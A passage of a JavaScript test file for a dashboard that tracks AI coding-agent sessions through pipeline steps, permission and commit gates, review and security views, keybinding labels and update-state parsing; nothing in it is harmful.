    "research",
    "debug",
    "plan",
    "build",
    "review",
    "security",
    "ship",
  ]);
  const flow = flowOf({
    cells: {
      brief: { at: 1, runs: 1, state: "done" },
      build: { at: 3, runs: 3, state: "done" },
      security: { at: 4, runs: 1, state: "running" },
    },
    mode: "manual",
    type: "",
  });
  deepStrictEqual(stripText(stripOf(flow, false)), [
    "workitem:done:1",
    "spec:pending:0",
    "research:pending:0",
    "debug:pending:0",
    "plan:pending:0",
    "build:done:3",
    "review:pending:0",
    "security:running:1",
    "ship:pending:0",
  ]);
});

test("in manual, the work item's cell stands for its brief, reproduction and proposal", () => {
  const flow = flowOf({
    cells: {
      brief: { at: 2, runs: 1, state: "running" },
      workitem: { at: 1, runs: 1, state: "done" },
    },
    mode: "manual",
    type: "bug",
  });
  strictEqual(stripText(stripOf(flow, false))[0], "workitem:running:1");
  strictEqual(
    statusOf(flow, { address: "t5", state: "live", status: "working" }).label,
    "FORGING · WORKITEM",
  );
});

test("an item's progress counts every pass of its steps, reviews too: a step run again adds one, a skipped one is not done", () => {
  const flow = flowOf({
    cells: {
      brief: { at: 1, runs: 1, state: "done" },
      build: { at: 5, runs: 1, state: "done" },
      plan: { at: 4, runs: 1, state: "done" },
      research: { at: 3, runs: 0, state: "skipped" },
      review: { at: 6, runs: 3, state: "done" },
      security: { at: 7, runs: 1, state: "done" },
      spec: { at: 2, runs: 1, state: "done" },
    },
  });
  deepStrictEqual(progressOf(stripOf(flow, false)), {
    done: 8,
    of: 10,
    steps: [
      "done",
      "done",
      "skipped",
      "done",
      "done",
      "done",
      "done",
      "done",
      "done",
      "pending",
    ],
  });
  // A step at work again: its earlier passes are done, the one at work is not yet.
  const again = flowOf({
    cells: { build: { at: 1, runs: 2, state: "running" } },
    type: "change",
  });
  deepStrictEqual(progressOf(stripOf(again, false)).steps, [
    "pending",
    "pending",
    "done",
    "running",
    "pending",
    "pending",
    "pending",
  ]);
});

test("a session that has quit its agent has ended; a finished item at work again forges", () => {
  const main = {
    id: "sp1",
    name: "orders",
    tabs: [{ id: "tb1", name: "claude" }],
  };
  const forges = [{ key: "/code/orders/.git", main, spaces: [main] }];
  const flows = [
    flowOf({
      cells: { plan: { at: 2, runs: 1, state: "running" } },
      key: "#1",
      terminal: "t1",
    }),
    flowOf({
      cells: {
        build: { at: 5, runs: 2, state: "running" },
        ship: { at: 4, runs: 1, state: "done" },
      },
      key: "#2",
      terminal: "t2",
    }),
    flowOf({
      cells: { ship: { at: 4, runs: 1, state: "done" } },
      key: "#3",
      terminal: "t3",
    }),
  ];
  const shell = { agent: false };
  const agent = { agent: true };
  const panes = [
    { branch: "a", program: shell, tab: "tb1", terminal: "t1", title: "zsh" },
    { branch: "b", program: agent, tab: "tb1", terminal: "t2", title: "two" },
    { branch: "c", program: shell, tab: "tb1", terminal: "t3", title: "zsh" },
  ];
  const terminals = ["t1", "t2", "t3"].map((address) => ({
    address,
    state: "live",
    status: "idle",
  }));
  const [{ cards }] = floorOf({
    flows,
    forges,
    panes,
    requests: [],
    terminals,
  });
  deepStrictEqual(
    cards.map((card) => [card.key, card.status.label]),
    [
      ["#2", "FORGING · BUILD"],
      ["#1", "ENDED"],
    ],
  );
});

test("a card waits while an agent its session dispatched waits, and its chip goes to the inbox", () => {
  const main = {
    id: "sp1",
    name: "orders",
    tabs: [{ id: "tb1", name: "claude" }],
  };
  const forges = [{ key: "/code/orders/.git", main, spaces: [main] }];
  const flows = [
    flowOf({
      cells: { build: { at: 3, runs: 1, state: "running" } },
      terminal: "t1",
    }),
  ];
  const panes = [
    {
      branch: "a",
      program: { agent: true },
      tab: "tb1",
      terminal: "t1",
      title: "one",
    },
  ];
  const terminals = [
    { address: "t1", state: "live", status: "idle" },
    {
      address: "t9",
      labels: { "forge.parent": "t1" },
      state: "live",
      status: "blocked",
    },
  ];
  const requests = [{ kind: "permission", terminal: "t9", tool_input: {} }];
  const [{ cards }] = floorOf({ flows, forges, panes, requests, terminals });
  deepStrictEqual(
    cards.map((card) => [card.status.label, card.inbox]),
    [["WAITING · PERMISSION", true]],
  );
});

test("a cracked golem is named by the cell it is on, not by an old failure", () => {
  const flow = flowOf({
    cells: {
      debug: { at: 1, runs: 1, state: "failed" },
      plan: { at: 5, runs: 1, state: "running" },
    },
    mode: "manual",
  });
  strictEqual(
    statusOf(flow, {
      address: "t5",
      labels: { "forge.state": "cracked" },
      state: "live",
      status: "idle",
    }).label,
    "CRACKED · PLAN",
  );
});

test("a step that will not run shows so: skipped, or never launched once the flow is over", () => {
  const flow = flowOf({
    cells: {
      brief: { at: 1, runs: 1, state: "done" },
      research: { at: 2, runs: 0, state: "skipped" },
      ship: { at: 3, runs: 1, state: "done" },
    },
  });
  deepStrictEqual(stripText(stripOf(flow, false)).slice(0, 3), [
    "brief:done:1",
    "spec:pending:0",
    "research:skipped:0",
  ]);
  deepStrictEqual(stripText(stripOf(flow, false, true)).slice(0, 3), [
    "brief:done:1",
    "spec:skipped:0",
    "research:skipped:0",
  ]);
});

test("a finished item leaves the floor once its session ends; one left half way stays as ended", () => {
  const main = {
    id: "sp1",
    name: "orders",
    tabs: [{ id: "tb1", name: "claude" }],
  };
  const forges = [{ key: "/code/orders/.git", main, spaces: [main] }];
  const shipped = { ship: { at: 9, runs: 1, state: "done" } };
  const flows = [
    flowOf({ cells: shipped, key: "#1", terminal: "t1" }),
    flowOf({ cells: shipped, key: "#2", terminal: "t2" }),
    flowOf({
      cells: { plan: { at: 2, runs: 1, state: "done" } },
      key: "#3",
      terminal: "t3",
    }),
  ];
  const panes = [
    {
      branch: "a",
      program: { agent: true },
      tab: "tb1",
      terminal: "t1",
      title: "one",
    },
  ];
  const terminals = [{ address: "t1", state: "live", status: "idle" }];
  const [{ cards }] = floorOf({
    flows,
    forges,
    panes,
    requests: [],
    terminals,
  });
  deepStrictEqual(
    cards.map((card) => [card.key, card.status.label]),
    [
      ["#1", "DONE"],
      ["#3", "ENDED"],
    ],
  );
});

test("a step and the next a moment apart: the work item's cell takes the later one", () => {
  const flow = flowOf({
    cells: {
      brief: { at: 7, runs: 1, state: "done" },
      reproduce: { at: 7, runs: 1, state: "running" },
      workitem: { at: 7, runs: 1, state: "done" },
    },
    mode: "manual",
    type: "bug",
  });
  strictEqual(stripText(stripOf(flow, false))[0], "workitem:running:1");
});

test("build tasks say whether the build is at work or done; a session whose agent works for it forges", () => {
  const main = {
    id: "sp1",
    name: "orders",
    tabs: [{ id: "tb1", name: "claude" }],
  };
  const forges = [{ key: "/code/orders/.git", main, spaces: [main] }];
  const tasks = { marks: ["green", "green"], of: 2 };
  const flows = [
    flowOf({
      cells: { build: { at: 3, runs: 1, state: "running" } },
      key: "#1",
      tasks,
      terminal: "t1",
    }),
    flowOf({
      cells: {
        build: { at: 3, runs: 1, state: "done" },
        security: { at: 4, runs: 1, state: "running" },
      },
      key: "#2",
      tasks,
      terminal: "t2",
    }),
  ];
  const panes = [
    {
      branch: "a",
      program: { agent: true },
      tab: "tb1",
      terminal: "t1",
      title: "one",
    },
    {
      branch: "b",
      program: { agent: true },
      tab: "tb1",
      terminal: "t2",
      title: "two",
    },
  ];
  const terminals = [
    { address: "t1", state: "live", status: "working" },
    { address: "t2", state: "live", status: "idle" },
    {
      address: "t3",
      labels: {
        "forge.agent": "forgerdr:security-auditor",
        "forge.parent": "t2",
      },
      state: "live",
      status: "working",
    },
  ];
  const [{ cards }] = floorOf({
    flows,
    forges,
    panes,
    requests: [],
    terminals,
  });
  deepStrictEqual(
    cards.map((card) => [
      card.key,
      card.tasks?.building,
      card.progress.done,
      card.status.label,
    ]),
    [
      ["#1", true, 0, "FORGING · BUILD"],
      ["#2", false, 1, "FORGING · SECURITY"],
    ],
  );
});

test("a card's flow is done once its pipeline's last cell is, and a break mends once another cell runs", () => {
  const live = { address: "t5", state: "live", status: "working" };
  strictEqual(
    statusOf(
      flowOf({
        cells: { comment: { at: 3, runs: 1, state: "done" } },
        type: "content",
      }),
      { ...live, status: "idle" },
    ).label,
    "DONE",
  );
  strictEqual(
    statusOf(
      flowOf({
        cells: {
          debug: { at: 2, runs: 1, state: "failed" },
          plan: { at: 3, runs: 1, state: "running" },
        },
        mode: "manual",
      }),
      live,
    ).label,
    "FORGING · PLAN",
  );
});

test("a cell launched by hand in an auto flow joins its strip; review lights while a reviewer works", () => {
  const flow = flowOf({
    cells: {
      debug: { at: 5, runs: 2, state: "done" },
      review: { at: 4, runs: 2, state: "done" },
    },
    type: "change",
  });
  deepStrictEqual(stripText(stripOf(flow, true)), [
    "spec:pending:0",
    "plan:pending:0",
    "build:pending:0",
    "review:running:2",
    "security:pending:0",
    "ship:pending:0",
    "debug:done:2",
  ]);
});

test("build tasks: the one at work, red or next, of how many", () => {
  deepStrictEqual(
    tasksOf(
      {
        marks: ["green", "green", "reviewed", "green", "red"],
        name: "restore_after_restart",
        of: 8,
      },
      true,
    ),
    {
      at: 5,
      building: true,
      marks: [
        "green",
        "green",
        "reviewed",
        "green",
        "red",
        "pending",
        "pending",
        "pending",
      ],
      name: "restore_after_restart",
      of: 8,
      red: true,
    },
  );
  strictEqual(tasksOf({ marks: ["green", null, "green"], of: 3 }, true).at, 2);
  strictEqual(tasksOf({ marks: ["green", "green"], of: 2 }, true).at, 2);
  strictEqual(
    tasksOf({ marks: ["green", "green"], of: 2 }, false).building,
    false,
  );
  strictEqual(tasksOf(null, true), null);
});

test("a strip cell's words: its name, and how often it ran only past once", () => {
  deepStrictEqual(cellWords(FLOW_CELL.spec, 0), { count: "", label: "SPEC" });
  deepStrictEqual(cellWords(FLOW_CELL.build, 1), { count: "", label: "BUILD" });
  deepStrictEqual(cellWords(FLOW_CELL.review, 3), {
    count: "×3",
    label: "REVIEW",
  });
  strictEqual(cellWords(FLOW_CELL.rootCause, 1).label, "ROOT CAUSE");
});

test("a dev server's port comes from its tab", () => {
  strictEqual(portOf([{ name: "claude" }, { name: "dev :4102" }]), 4102);
  strictEqual(portOf([{ name: "dev server" }]), undefined);
});

test("a card says what its flow waits on first, then whether it broke, is done, has ended or forges", () => {
  const live = (status, labels = {}) => ({
    address: "t5",
    labels,
    state: "live",
    status,
  });
  const gate = {
    kind: "gate",
    terminal: "t5",
    tool_input: {
      questions: [{ header: "Gate commit", options: [], question: "Commit?" }],
    },
  };
  const running = flowOf({
    cells: { plan: { at: 2, runs: 1, state: "running" } },
  });
  const status = (flow, terminal, request) => {
    const { kind, label } = statusOf(flow, terminal, request);
    return `${kind}|${label}`;
  };
  strictEqual(
    status(running, live("blocked"), gate),
    "waiting|WAITING · COMMIT GATE",
  );
  strictEqual(
    status(running, live("blocked"), { ...gate, kind: "plan" }),
    "waiting|WAITING · PLAN",
  );
  strictEqual(
    status(
      flowOf({ cells: { plan: { at: 2, runs: 1, state: "waiting" } } }),
      live("done"),
    ),
    "waiting|WAITING · PLAN GATE",
  );
  strictEqual(status(running, live("blocked")), "waiting|WAITING");
  strictEqual(
    status(running, live("idle", { "forge.state": "cracked" })),
    "cracked|CRACKED · PLAN",
  );
  strictEqual(
    status(
      flowOf({ cells: { reproduce: { at: 2, runs: 1, state: "failed" } } }),
      live("idle"),
    ),
    "cracked|CRACKED · REPRODUCE",
  );
  const shipped = flowOf({
    cells: { ship: { at: 9, runs: 1, state: "done" } },
    pr: { number: 40, url: "u" },
  });
  strictEqual(status(shipped, undefined), "done|DONE · PR #40");
  strictEqual(status(running, undefined), "ended|ENDED");
  strictEqual(status(running, live("working")), "forging|FORGING · PLAN");
  strictEqual(
    status(
      flowOf({ cells: { "root-cause": { at: 3, runs: 1, state: "done" } } }),
      live("idle"),
    ),
    "forging|FORGING · ROOT CAUSE",
  );
  strictEqual(CARD_STATUS.waiting, "waiting");
  strictEqual(FLOW_CELL.rootCause, "root-cause");
});

test("a question headed by a gate of understanding names that gate on its card; any other question stays one", () => {
  const blocked = { address: "t5", state: "live", status: "blocked" };
  const running = flowOf({
    cells: { plan: { at: 2, runs: 1, state: "running" } },
  });
  const asked = (kind, header) =>
    statusOf(running, blocked, {
      kind,
      terminal: "t5",
      tool_input: {
        questions: [{ header, options: [], question: "Go on?" }],
      },
    }).label;
  strictEqual(asked("question", "Plan"), "WAITING · PLAN GATE");
  strictEqual(asked("question", "Verdict"), "WAITING · VERDICT GATE");
  strictEqual(asked("question", " Design "), "WAITING · DESIGN GATE");
  strictEqual(asked("question", zoomQuestion.header), "WAITING · QUESTION");
  strictEqual(asked("gate", "Gate commit"), "WAITING · COMMIT GATE");
  strictEqual(asked("gate", " Gate push "), "WAITING · PUSH GATE");
});

test("every gate of understanding the floor names is one the standards' Gates section names", () => {
  const standards = readFileSync(
    new URL("../rules/standards.md", import.meta.url),
    "utf8",
  );
  const start = standards.indexOf("\n## Gates\n");
  const gates = standards.slice(start, standards.indexOf("\n## ", start + 1));
  deepStrictEqual(
    UNDERSTANDING_GATES.filter((header) => !gates.includes(`\`${header}\``)),
    [],
  );
});

test("the floor: every forge in the bar's order, its cards by urgency, then its untracked sessions", () => {
  const main = {
    id: "sp1",
    name: "orders",
    tabs: [
      { id: "tb1", name: "claude · main" },
      { id: "tb5", name: "claude · review" },
    ],
  };
  const worktree = {
    id: "sp2",
    name: "approval-inbox",
    tabs: [
      { id: "tb2", name: "claude · inbox" },
      { id: "tb3", name: "dev :4102" },
    ],
  };
  const dotfiles = {
    id: "sp3",
    name: "dotfiles",
    tabs: [{ id: "tb4", name: "shell" }],
  };
  const forges = [
    { key: "/code/orders/.git", main, spaces: [main, worktree] },
    { key: "space:sp3", main: dotfiles, spaces: [dotfiles] },
  ];
  const agent = { agent: true };
  const panes = [
    {
      branch: "main",
      program: agent,
      tab: "tb1",
      terminal: "t5",
      title: "claude · main",
    },
    {
      branch: "feature/#12-approval-inbox",
      program: agent,
      tab: "tb2",
      terminal: "t6",
      title: "claude · inbox",
    },
    {
      branch: null,
      program: { agent: false },
      tab: "tb3",
      terminal: "t7",
      title: "dev",
    },
    {
      branch: "main",
      program: agent,
      tab: "tb5",
      terminal: "t8",
      title: "claude · review",
    },
    {
      branch: null,
      program: agent,
      tab: "tb4",
      terminal: "t2",
      title: "claude · dots",
    },
  ];
  const terminals = [
    { address: "t5", state: "live", status: "working" },
    { address: "t6", state: "live", status: "blocked" },
    { address: "t7", state: "live", status: "idle" },
    { address: "t8", state: "live", status: "idle" },
    { address: "t2", state: "live", status: "idle" },
    {
      address: "t9",
      labels: { "forge.agent": "forgerdr:reviewer", "forge.parent": "t5" },
      state: "live",
      status: "working",
    },
  ];
  const flows = [
    flowOf({
      cells: { build: { at: 3, runs: 1, state: "running" } },
      created: 1,
      terminal: "t5",
    }),
    flowOf({
      cells: { plan: { at: 3, runs: 1, state: "running" } },
      created: 2,
      key: "#12",
      terminal: "t6",
    }),
    flowOf({
      created: 3,
      key: "#7",
      repo: "/code/shop/.git",
      terminal: "t40",
      title: "lanes overflow",
    }),
    flowOf({ created: 4, key: "#41", terminal: "t41" }),
    flowOf({ created: 5, key: "#42", repo: "", terminal: "t42" }),
  ];
  const requests = [{ kind: "permission", terminal: "t6", tool_input: {} }];
  const floor = floorOf({ flows, forges, panes, requests, terminals });
  deepStrictEqual(
    floor.map((forge) => [
      forge.key,
      forge.name,
      forge.cards.map((card) => card.key),
      forge.untracked.map((one) => one.terminal),
    ]),
    [
      ["/code/orders/.git", "orders", ["#12", "#15", "#41"], ["t8"]],
      ["space:sp3", "dotfiles", [], ["t2"]],
      ["/code/shop/.git", "shop", ["#7"], []],
      ["elsewhere", "elsewhere", ["#42"], []],
    ],
  );
  const [waiting, forging] = floor[0].cards;
  deepStrictEqual(
    [waiting.status.label, waiting.branch, waiting.port],
    ["WAITING · PERMISSION", "feature/#12-approval-inbox", 4102],
  );
  deepStrictEqual(
    [forging.status.label, forging.branch, forging.port],
    ["FORGING · BUILD", "main", undefined],
  );
  strictEqual(
    forging.strip.find((cell) => cell.cell === "review").state,
    "running",
  );
  deepStrictEqual(floor[0].untracked[0], {
    space: "orders",
    status: "idle",
    terminal: "t8",
    title: "claude · review",
  });
  deepStrictEqual(floor[0].counts, {
    cracked: 0,
    done: 0,
    forging: 1,
    waiting: 1,
  });
  deepStrictEqual(floorCounts(floor), {
    cracked: 0,
    done: 0,
    forging: 1,
    waiting: 1,
  });
  strictEqual(floor[2].cards[0].status.kind, "ended");
  strictEqual(floorMood(floor[0].counts), "needs");
  strictEqual(
    floorMood({ cracked: 1, done: 1, forging: 1, waiting: 0 }),
    "error",
  );
  strictEqual(
    floorMood({ cracked: 0, done: 0, forging: 0, waiting: 0 }),
    "idle",
  );
});

test("a review session's pick and comment gate wait in its view, not as options in the inbox", () => {
  /** @param {string} header @param {string} terminal */
  const asked = (header, terminal) => ({
    agent_type: "",
    created: 1,
    cwd: "/r",
    id: "a",
    kind: header.startsWith("Gate ") ? "gate" : "question",
    session_id: "s",
    terminal,
    tool_input: {
      questions: [
        {
          header,
          options: [{ label: "Publish" }, { label: "Not yet" }],
          question: "Publish?",
        },
      ],
    },
    tool_name: "AskUserQuestion",
  });
  const terminals = [
    { address: "t7", labels: { "forge.review": "other" } },
    { address: "t8", labels: {} },
    { address: "t5", labels: { "forge.review": "own" } },
  ];
  strictEqual(reviewAskOf(asked("Review pick", "t7"), terminals), true);
  strictEqual(reviewAskOf(asked("Gate comment", "t7"), terminals), true);
  strictEqual(reviewAskOf(asked("Gate commit", "t7"), terminals), false);
  strictEqual(reviewAskOf(asked("Gate comment", "t8"), terminals), false);
  strictEqual(reviewAskOf(asked("Review pick", "t9"), terminals), false);
  strictEqual(reviewAskOf(asked("Security fix", "t7"), terminals), false);
  strictEqual(reviewAskOf(asked("Review pick", "t5"), terminals), true);
  strictEqual(reviewAskOf(asked("Gate comment", "t5"), terminals), true);
  strictEqual(reviewAskOf(asked("Security fix", "t5"), terminals), false);
});

test("a security session's fix question waits in its security view, and nothing else it asks does", () => {
  /** @param {string} header @param {string} terminal */
  const asked = (header, terminal) => ({
    agent_type: "",
    created: 1,
    cwd: "/r",
    id: "a",
    kind: header.startsWith("Gate ") ? "gate" : "question",
    session_id: "s",
    terminal,
    tool_input: {
      questions: [
        {
          header,
          options: [{ label: "Fix" }, { label: "Skip" }],
          question: "Fix which?",
        },
      ],
    },
    tool_name: "AskUserQuestion",
  });
  const terminals = [
    {
      address: "t6",
      labels: { "forge.review": "security", "forge.view": "tb-sec" },
    },
  ];
  strictEqual(reviewAskOf(asked("Security fix", "t6"), terminals), true);
  strictEqual(reviewAskOf(asked("Gate comment", "t6"), terminals), false);
  strictEqual(reviewAskOf(asked("Review pick", "t6"), terminals), false);
});

test("a session's questions take the human to the tab of the view that answers them", () => {
  const terminals = [
    {
      address: "t6",
      labels: { "forge.review": "security", "forge.view": "tb-sec" },
    },
    { address: "t7", labels: { "forge.tab": "tb-42" } },
    {
      address: "t8",
      labels: { "forge.tab": "tb-42", "forge.view": "tb-sec" },
    },
    { address: "t9", labels: {} },
    { address: "t5", labels: { "forge.tab": "tb-42", "forge.view": "" } },
  ];
  strictEqual(viewTabOf("t6", terminals), "tb-sec");
  strictEqual(viewTabOf("t7", terminals), "tb-42");
  strictEqual(viewTabOf("t8", terminals), "tb-sec");
  strictEqual(viewTabOf("t9", terminals), "");
  strictEqual(viewTabOf("t5", terminals), "tb-42");
  strictEqual(viewTabOf("t10", terminals), "");
});

test("a review session's question takes the human to its review's tab", () => {
  const terminals = [
    {
      address: "t7",
      labels: { "forge.review": "other", "forge.tab": "tb-42" },
    },
    { address: "t8", labels: {} },
  ];
  strictEqual(reviewTabOf("t7", terminals), "tb-42");
  strictEqual(reviewTabOf("t8", terminals), "");
  strictEqual(reviewTabOf("t9", terminals), "");
});

const REVIEW_SPACES = [
  { id: "sp1", tabs: [{ id: "tb-1" }, { id: "tb-42" }] },
  { id: "sp2", tabs: [{ id: "tb-9" }] },
];
const CLAUDE_PROGRAM = {
  agent: true,
  color: null,
  icon: null,
  key: "claude",
  name: "Claude Code",
  shell: false,
  tile: null,
  tint: false,
};

test("a review session parked behind its view is in the space of the view's tab", () => {
  strictEqual(
    spaceOfTerminal(
      { address: "t7", labels: { "forge.tab": "tb-42" } },
      REVIEW_SPACES,
    ),
    "sp1",
  );
  strictEqual(
    spaceOfTerminal(
      { address: "t8", labels: { "herdr.space": "sp2" } },
      REVIEW_SPACES,
    ),
    "sp2",
  );
  strictEqual(
    spaceOfTerminal({ address: "t9", labels: {} }, REVIEW_SPACES),
    null,
  );
});

test("a parked review session is a golem of its view's forge, at work as its terminal says", () => {
  const listed = [{ address: "t5", space: "sp2", status: "idle" }];
  const terminals = [
    { address: "t5", labels: { "herdr.space": "sp2" }, status: "idle" },
    {
      address: "t7",
      labels: { "forge.tab": "tb-42" },
      program: CLAUDE_PROGRAM,
      state: "live",
      status: "working",
      title: "PR 42",
    },
    {
      address: "t8",
      labels: { "forge.tab": "tb-gone" },
      program: CLAUDE_PROGRAM,
      state: "live",
      status: "working",
    },
    {
      address: "t9",
      labels: { "forge.tab": "tb-42" },
      program: CLAUDE_PROGRAM,
      state: "finished",
      status: "idle",
    },
  ];
  deepStrictEqual(
    withParkedAgents(listed, terminals, REVIEW_SPACES).map((agent) => [
      agent.address,
      agent.space,
      agent.tab,
      agent.status,
      agent.pane,
    ]),
    [
      ["t5", "sp2", undefined, "idle", undefined],
      ["t7", "sp1", "tb-42", "working", ""],
    ],
  );
  strictEqual(
    withParkedAgents(listed, terminals, REVIEW_SPACES).find(
      (agent) => agent.address === "t7",
    )?.since,
    null,
  );
});

test("the golems a parked review session spawns have their lanes in its view's space", () => {
  const terminals = [
    {
      address: "t7",
      labels: { "forge.tab": "tb-42" },
      records: { a1: { state: "working", title: "explore" } },
      state: "live",
      status: "working",
      title: "PR 42",
    },
  ];
  strictEqual(forgeLanes(["sp1"], terminals, {}, {}, REVIEW_SPACES).length, 1);
  strictEqual(forgeLanes(["sp2"], terminals, {}, {}, REVIEW_SPACES).length, 0);
});

test("a parked review session goes once its view's tab, seen alive before, is gone; never at a start that has not seen it", () => {
  const terminals = [
    { address: "t7", labels: { "forge.tab": "tb-42" }, state: "live" },
    { address: "t8", labels: { "forge.tab": "tb-9" }, state: "live" },
    { address: "t9", labels: {}, state: "live" },
  ];
  const first = orphanedReviews(terminals, [], new Set());
  deepStrictEqual(first.orphans, []);
  const second = orphanedReviews(terminals, REVIEW_SPACES, first.seen);
  deepStrictEqual(second.orphans, []);
  const third = orphanedReviews(
    terminals,
    [
      { id: "sp1", tabs: [{ id: "tb-1" }] },
      { id: "sp2", tabs: [{ id: "tb-9" }] },
    ],
    second.seen,
  );
  deepStrictEqual(third.orphans, ["t7"]);
});

test("a binding reads as its keycaps, the minus key too", () => {
  deepStrictEqual(keyCaps("cmd-shift-d"), ["⌘", "⇧", "D"]);
  deepStrictEqual(keyCaps("cmd--"), ["⌘", "-"]);
  deepStrictEqual(keyCaps("-"), ["-"]);
  deepStrictEqual(keyCaps("shift-pageup"), ["⇧", "PgUp"]);
  deepStrictEqual(keyCaps("f2"), ["F2"]);
  deepStrictEqual(keyCaps("cmd-alt-left"), ["⌘", "⌥", "←"]);
  deepStrictEqual(keyCaps("ctrl-alt-shift-escape"), ["⌃", "⌥", "⇧", "Esc"]);
  strictEqual(keyLabel("cmd--"), "⌘-");
});

// The manual's reporter in tests where every binding reads: a report fails the test.
const unreported = (where, error) => fail(`${where}: ${error}`);

test("an action reads as the manual names it, or as its own words", () => {
  strictEqual(actionLabel("pane.split:right", unreported), "Split right");
  strictEqual(actionLabel("forgerdr-dev.start", unreported), "Start work");
  strictEqual(actionLabel("foo.bar_baz:x", unreported), "Foo bar baz x");
  strictEqual(
    actionLabel(
      JSON.stringify({
        args: { argv: ["sh"], name: "forgerdr review" },
        command: "tab.new",
      }),
      unreported,
    ),
    "Review pull requests",
  );
  strictEqual(
    actionLabel(
      JSON.stringify({ args: { px: 240 }, command: "layout.resize" }),
      unreported,
    ),
    "Layout resize",
  );
});

test("a binding the manual cannot read is reported, and reads as its own words", () => {
  const reported = [];
  const label = actionLabel("{not json", (where, error) =>
    reported.push([where, error instanceof SyntaxError]),
  );
  strictEqual(label, "{not json");
  deepStrictEqual(reported, [
    ["the manual cannot read the binding {not json", true],
  ]);
});

test("the manual reports a binding it lists and cannot read once, and none it leaves out", () => {
  const reported = [];
  keyRows(
    [
      { action: "{not json", keys: "cmd-y", section: "global" },
      { action: "{another layout's", keys: "cmd-u", section: "layout:other" },
      { action: "{a mod's", keys: "cmd-j", section: "mod:editor" },
    ],
    (where) => reported.push(where),
  );
  deepStrictEqual(reported, ["the manual cannot read the binding {not json"]);
});

test("the manual groups the app's keys by what they work, numbered ones in one row, typing aids left out", () => {
  const rows = keyRows(
    [
      { action: "tab.select:2", keys: "cmd-2", section: "global" },
      { action: "pane.split:right", keys: "cmd-d", section: "global" },
      { action: "tab.select:1", keys: "cmd-1", section: "global" },
      { action: "tab.next", keys: "ctrl-tab", section: "global" },
      { action: "tab.next", keys: "cmd-shift-]", section: "global" },
      { action: "app.palette", keys: "cmd-shift-p", section: "global" },
      { action: "forgerdr.inbox", keys: "cmd-i", section: "layout:forgerdr" },
      { action: "app.quit", keys: "cmd-q", section: "layout:other" },
      { action: "editor.save", keys: "cmd-s", section: "mod:editor" },
      { action: "terminal.copy", keys: "cmd-c", section: "terminal" },
      { action: "send:\u001bb", keys: "alt-left", section: "terminal" },
    ],
    unreported,
  );
  deepStrictEqual(
    rows
      .filter((row) => row.keys.length > 0)
      .map(({ section, label, keys, range }) => [section, label, keys, range]),
    [
      [MANUAL_SECTION.forges, "Split right", ["cmd-d"], false],
      [
        MANUAL_SECTION.sessions,
        "Next session",
        ["ctrl-tab", "cmd-shift-]"],
        false,
      ],
      [MANUAL_SECTION.sessions, "Show session 1–2", ["cmd-1", "cmd-2"], true],
      [MANUAL_SECTION.forge, "Command palette", ["cmd-shift-p"], false],
      [MANUAL_SECTION.forge, "Inbox", ["cmd-i"], false],
      [MANUAL_SECTION.terminal, "Copy", ["cmd-c"], false],
    ],
  );
});

test("the manual lists forgerdr's own commands with no key too, so they can be bound", () => {
  const rows = keyRows(
    [
      {
        action: "forgerdr.inbox",
        keys: "cmd-alt-i",
        section: "layout:forgerdr",
      },
    ],
    unreported,
  );
  deepStrictEqual(
    rows
      .filter((row) => row.section === MANUAL_SECTION.forge)
      .map(({ label, keys, detail }) => [label, keys, detail]),
    [
      ["Start work", [], "forgerdr.start"],
      ["Inbox", ["cmd-alt-i"], "forgerdr.inbox"],
      ["Forge floor", [], "forgerdr.floor"],
      ["Forge mode", [], "forgerdr.mode"],
      ["New worktree", [], "forgerdr.worktree-new"],
      ["Remove worktree", [], "forgerdr.worktree-remove"],
      ["Fold or unfold the golem lanes", [], "forgerdr.lanes"],
      ["Motion off or on", [], "forgerdr.motion"],
      ["Smith's manual", [], "forgerdr.manual"],
    ],
  );
});

test("the manual lists forgerdr's commands from the cheat sheet, a description on the next line too", () => {
  const sheet = readFileSync(
    new URL("../references/cheatsheet.txt", import.meta.url),
    "utf8",
  );
  const rows = commandRows(sheet);
  const spec = rows.find((row) => row.label === "/forgerdr:spec <idea>");
  deepStrictEqual(spec, {
    detail: "study and design before code (spike, bounded, architectural)",
    keys: [],
    label: "/forgerdr:spec <idea>",
    range: false,
    section: MANUAL_SECTION.commands,
  });
  strictEqual(
    rows.find((row) => row.label.startsWith("/forgerdr:workitem"))?.detail,
    "items in the current clone",
  );
  strictEqual(
    rows.every((row) => row.detail !== ""),
    true,
  );
});

test("the manual's search keeps the rows whose words or keys hold it", () => {
  const rows = keyRows(
    [
      { action: "pane.split:right", keys: "cmd-d", section: "global" },
      { action: "pane.split:down", keys: "cmd-shift-d", section: "global" },
      { action: "pane.zoom", keys: "cmd-shift-enter", section: "global" },
    ],
    unreported,
  );
  deepStrictEqual(
    filterRows(rows, " SPLIT ").map((row) => row.label),
    ["Split right", "Split down"],
  );
  deepStrictEqual(
    filterRows(rows, "shift-enter").map((row) => row.label),
    ["Zoom pane"],
  );
  strictEqual(filterRows(rows, "").length, rows.length);
});

test("versions compare by their numbers, not their letters", () => {
  strictEqual(newerVersion("0.10.0", "0.9.9"), true);
  strictEqual(newerVersion("0.35.0", "0.35.0"), false);
  strictEqual(newerVersion("0.35.0", "1.0.0"), false);
});

const UPDATE = Object.freeze({
  applied: null,
  applying: null,
  checked: 1000,
  error: null,
  installed: "0.35.0",
  latest: "0.36.0",
  pieces: [],
  step: null,
});

test("the update's state is read only in the shape forge-update.sh writes", () => {
  deepStrictEqual(
    parseUpdate(JSON.stringify({ ...UPDATE, updated: 5 })),
    UPDATE,
  );
  deepStrictEqual(
    parseUpdate('{"installed":"0.35.0","latest":"0.36.0","checked":1000}'),
    UPDATE,
  );
  strictEqual(parseUpdate("not json"), null);
  strictEqual(parseUpdate("[]"), null);
  strictEqual(parseUpdate('{"installed":3,"latest":"0.36.0"}'), null);
  strictEqual(
    parseUpdate(
      '{"installed":"0.35.0","latest":"0.36.0","checked":1,"applying":"soon"}',
    ),
    null,
  );
});

test("the update's state reads the piece said last and each piece said, dropping any not in shape", () => {
  const here = { detail: "", piece: "jq", result: PIECE_RESULT.here };
  const missing = {
    detail: "needs your password",
    piece: "font",
    result: PIECE_RESULT.missing,
  };
  deepStrictEqual(
    parseUpdate(
      JSON.stringify({
        ...UPDATE,
        pieces: [
          here,
          { detail: "", piece: "x", result: "exploded" },
          { piece: "y", result: "here" },
          { detail: "", piece: 3, result: "here" },
          { detail: "", piece: "", result: "here" },
          "jq\there\t",
          null,
          ["jq", "here", ""],
          missing,
        ],
        step: "font",
      }),
    ),
    { ...UPDATE, pieces: [here, missing], step: "font" },
  );
  deepStrictEqual(
